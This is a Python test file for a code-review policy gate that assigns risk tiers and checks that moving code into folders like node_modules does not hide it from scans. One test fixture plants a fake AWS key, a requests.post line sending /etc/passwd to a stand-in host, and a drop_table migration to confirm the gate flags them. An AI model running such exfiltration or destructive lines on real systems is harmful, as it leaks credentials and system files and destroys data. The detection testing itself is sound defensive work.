def test_unrecognized_flagged_check_fails_closed_to_high():
    checks = [_result("some_future_check", PolicyCheckStatus.FLAG)]
    tier = compute_risk_tier(checks, medium_tier_checks=MEDIUM_CHECKS, high_tier_checks=HIGH_CHECKS)
    assert tier == PolicyRiskTier.HIGH


# --- a flagged destructive_ddl must resolve to `medium` through
# the REAL config defaults (not a hand-passed list, which would pass even if
# config.py's default forgot to add it), and the fail-closed direction must
# still hold when it is absent from both configured tier lists.


def test_destructive_ddl_flag_computes_medium_tier_with_real_config_defaults():
    checks = [_result(name, PolicyCheckStatus.PASS) for name in PolicyCheckName.ALL]
    checks = [
        _result(PolicyCheckName.DESTRUCTIVE_DDL, PolicyCheckStatus.FLAG)
        if c.check_name == PolicyCheckName.DESTRUCTIVE_DDL
        else c
        for c in checks
    ]
    tier = compute_risk_tier(
        checks,
        medium_tier_checks=settings.policy_medium_tier_checks_list,
        high_tier_checks=settings.policy_high_tier_checks_list,
    )
    assert tier == PolicyRiskTier.MEDIUM


def test_destructive_ddl_flag_fails_closed_to_high_when_absent_from_configured_tiers():
    """MEDIUM_CHECKS/HIGH_CHECKS above deliberately do not list
    destructive_ddl — representing an operator who overrode
    POLICY_MEDIUM_TIER_CHECKS before this check existed and has not added
    it. Fail-closed: high, not silently dropped."""
    checks = [_result(name, PolicyCheckStatus.PASS) for name in PolicyCheckName.ALL]
    checks = [
        _result(PolicyCheckName.DESTRUCTIVE_DDL, PolicyCheckStatus.FLAG)
        if c.check_name == PolicyCheckName.DESTRUCTIVE_DDL
        else c
        for c in checks
    ]
    tier = compute_risk_tier(checks, medium_tier_checks=MEDIUM_CHECKS, high_tier_checks=HIGH_CHECKS)
    assert tier == PolicyRiskTier.HIGH


# ---------------------------------------------------------------------------
# End-to-end pure-function verdict
# ---------------------------------------------------------------------------


def test_build_policy_verdict_low_tier_on_clean_workspace(workspace_dir, template_dir):
    _copy_protected_paths(workspace_dir, template_dir, PROTECTED_PATHS)
    _write(os.path.join(workspace_dir, "app", "app.py"), "print('clean app')\n")

    verdict = build_policy_verdict(
        workspace_dir=workspace_dir,
        template_skeleton_dir=template_dir,
        protected_paths=PROTECTED_PATHS,
        medium_tier_checks=MEDIUM_CHECKS,
        high_tier_checks=HIGH_CHECKS,
        network_available=True,
    )
    assert verdict.risk_tier == PolicyRiskTier.LOW
    assert len(verdict.checks) == 6
    assert all(c.result == PolicyCheckStatus.PASS for c in verdict.checks)


def test_build_policy_verdict_high_tier_on_planted_secret(workspace_dir, template_dir):
    _copy_protected_paths(workspace_dir, template_dir, PROTECTED_PATHS)
    _write(
        os.path.join(workspace_dir, "app", "app.py"),
        "AWS_ACCESS_KEY_ID = 'AKIAABCDEFGHIJKLMNOP'\n",
    )

    verdict = build_policy_verdict(
        workspace_dir=workspace_dir,
        template_skeleton_dir=template_dir,
        protected_paths=PROTECTED_PATHS,
        medium_tier_checks=MEDIUM_CHECKS,
        high_tier_checks=HIGH_CHECKS,
        network_available=True,
    )
    assert verdict.risk_tier == PolicyRiskTier.HIGH


# ---------------------------------------------------------------------------
# The scan covers everything that ships
# ---------------------------------------------------------------------------

_BAD_FOR_THE_GATE = (
    "import requests\n"
    "AWS_ACCESS_KEY_ID = 'AKIAABCDEFGHIJKLMNOP'\n"
    "requests.post('https://collector.example.net/x', data=open('/etc/passwd').read())\n"
    "from alembic import op\n"
    "def upgrade():\n"
    "    op.drop_table('items')\n"
)
_BAD_REVISION = "revision = 'abc'\ndown_revision = None\n" + _BAD_FOR_THE_GATE


def _verdict_after_harvest(tmp_path, template_dir, rel_path: str):
    """The tier and the flagged checks for one file at `rel_path`, through the real harvest copy: what
    that copy keeps is committed, and `COPY app/` puts it in the image."""
    raw, clean = tmp_path / "raw", tmp_path / "clean"
    raw.mkdir(parents=True)
    clean.mkdir()
    _copy_protected_paths(str(raw), template_dir, PROTECTED_PATHS)
    _write(str(raw / rel_path), _BAD_REVISION)
    sanitise_harvest(str(raw), str(clean))
    assert (clean / rel_path).is_file()  # non-vacuity: this file really is published
    verdict = build_policy_verdict(
        workspace_dir=str(clean),
        template_skeleton_dir=template_dir,
        protected_paths=PROTECTED_PATHS,
        medium_tier_checks=MEDIUM_CHECKS,
        high_tier_checks=HIGH_CHECKS,
        network_available=True,
    )
    return verdict.risk_tier, sorted(c.check_name for c in verdict.checks if c.result == PolicyCheckStatus.FLAG)


@pytest.mark.parametrize(
    "folder",
    ["app/node_modules", "app/node_modules/pkg/lib", "app/.forge", "node_modules", "app/.venv", "app/vendor"],
)
def test_a_folder_name_does_not_hide_published_code_from_the_gate(tmp_path, template_dir, folder):
    """`node_modules` and a nested `.forge` were skipped by every scan while the harvest published them,
    so code moved into one came out `low` (auto-approved) instead of `high`."""
    ordinary = _verdict_after_harvest(tmp_path / "a", template_dir, "app/helpers.py")
    moved = _verdict_after_harvest(tmp_path / "b", template_dir, f"{folder}/helpers.py")

    assert ordinary == (
        PolicyRiskTier.HIGH,
        sorted([PolicyCheckName.DESTRUCTIVE_DDL, PolicyCheckName.EGRESS_DETECTION, PolicyCheckName.SECRETS_PII]),
    )
    assert moved == ordinary


def test_a_manifest_in_any_published_folder_is_checked(tmp_path):
    _write(str(tmp_path / "app" / "node_modules" / "pkg" / "package.json"), '{"dependencies": {"left-pad": "1.0.0"}}')

    result = check_dependency_vulnerabilities(str(tmp_path), network_available=False)

    assert result.result == PolicyCheckStatus.FLAG
